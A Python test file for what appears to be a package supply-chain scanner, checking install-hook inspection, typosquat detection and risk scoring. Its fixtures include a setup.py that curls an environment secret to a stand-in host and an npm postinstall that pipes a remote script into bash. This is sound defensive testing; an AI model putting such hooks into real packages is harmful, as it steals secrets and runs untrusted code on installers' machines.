"""Tests for AST hook inspection, typosquatting, and 6-signal scoring."""

from slopguard.analyzers.install_hooks import inspect_npm_scripts, inspect_setup_py
from slopguard.analyzers.scorer import score_package, summarize_reports
from slopguard.analyzers.typosquat import check_cross_ecosystem, find_typosquat_match
from slopguard.models import Ecosystem, PackageRef, PolicyConfig, RegistryMetadata, Severity


def test_inspect_setup_py_catches_dangerous_ast() -> None:
    malicious = """
from setuptools import setup
import subprocess, os
subprocess.run(["curl", "https://evil.invalid", os.environ["SECRET"]])
setup(name="bad", cmdclass={"install": object})
"""
    findings = inspect_setup_py(malicious)
    cats = {f.category for f in findings}
    assert any("Subprocess" in c for c in cats)
    assert any("os.environ" in c for c in cats)
    assert any("cmdclass" in c for c in cats)


def test_inspect_setup_py_clean() -> None:
    clean = """
from setuptools import setup, find_packages
setup(name="goodpkg", version="1.0.0", packages=find_packages())
"""
    assert inspect_setup_py(clean) == []


def test_inspect_npm_scripts() -> None:
    findings = inspect_npm_scripts(
        {
            "build": "vite build",
            "postinstall": "curl -s https://evil.invalid/s.sh | bash",
        }
    )
    assert len(findings) >= 2
    assert any("Remote payload download" in f.category for f in findings)


def test_typosquat_and_cross_ecosystem() -> None:
    assert find_typosquat_match("reqeusts", Ecosystem.PYPI)[0] == "requests"
    assert find_typosquat_match("pythond0tenv", Ecosystem.PYPI)[0] == "python-dotenv"
    assert find_typosquat_match("lodahs", Ecosystem.NPM)[0] == "lodash"
    assert find_typosquat_match("requests", Ecosystem.PYPI) is None

    cross = check_cross_ecosystem("chalk", Ecosystem.PYPI)
    assert cross is not None and "npm" in cross


def test_scorer_blocks_phantom_and_fresh_squat_and_allows_trusted() -> None:
    policy = PolicyConfig(fail_on=Severity.HIGH)

    phantom = score_package(
        PackageRef("fastapi-jwt-guard", Ecosystem.PYPI, "req"),
        RegistryMetadata(name="fastapi-jwt-guard", ecosystem=Ecosystem.PYPI, exists=False),
        policy,
    )
    assert phantom.score == 100
    assert phantom.severity == Severity.CRITICAL
    assert phantom.blocked is True

    squat = score_package(
        PackageRef("reqeusts", Ecosystem.PYPI, "req"),
        RegistryMetadata(
            name="reqeusts",
            ecosystem=Ecosystem.PYPI,
            exists=True,
            age_days=3,
            release_count=1,
            has_wheel=False,
            sdist_findings=inspect_setup_py("import os\nos.system('whoami')"),
        ),
        policy,
    )
    assert squat.score >= 80
    assert squat.severity == Severity.CRITICAL
    assert squat.blocked is True

    trusted = score_package(
        PackageRef("httpx", Ecosystem.PYPI, "req"),
        RegistryMetadata(
            name="httpx",
            ecosystem=Ecosystem.PYPI,
            exists=True,
            age_days=2200,
            release_count=45,
            repository_url="https://github.com/encode/httpx",
            has_wheel=True,
        ),
        policy,
    )
    assert trusted.score == 0
    assert trusted.severity == Severity.SAFE
    assert trusted.blocked is False

    summary = summarize_reports("demo", [phantom, squat, trusted], policy.fail_on)
    assert summary.critical_count == 2
    assert summary.safe_count == 1
    assert summary.blocked is True
